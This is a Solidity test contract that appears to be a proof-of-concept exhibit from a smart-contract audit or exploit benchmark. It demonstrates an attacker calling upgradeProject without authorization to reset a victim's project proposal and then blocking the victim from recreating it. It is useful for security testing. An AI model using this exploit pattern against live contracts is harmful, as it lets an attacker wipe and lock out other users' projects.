// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        bytes32 pid = projectId;

        // Victim creates a project with a proposal request (normal use)
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");

        (, bytes32 beforeProposalID, ) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposalID != bytes32(0), "proposal not set");

        // Attacker resets the victim's project without authorization
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposalID, ) = blueprint.getProjectInfo(pid);
        assertEq(afterProposalID, bytes32(0), "proposal not reset");

        // Victim tries to recreate the proposal on the same projectId
        vm.prank(victim);
        (bool success, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                pid,
                "base64RecParam2",
                "https://server2"
            )
        );
        assertFalse(success, "victim could recreate project");
    }
}
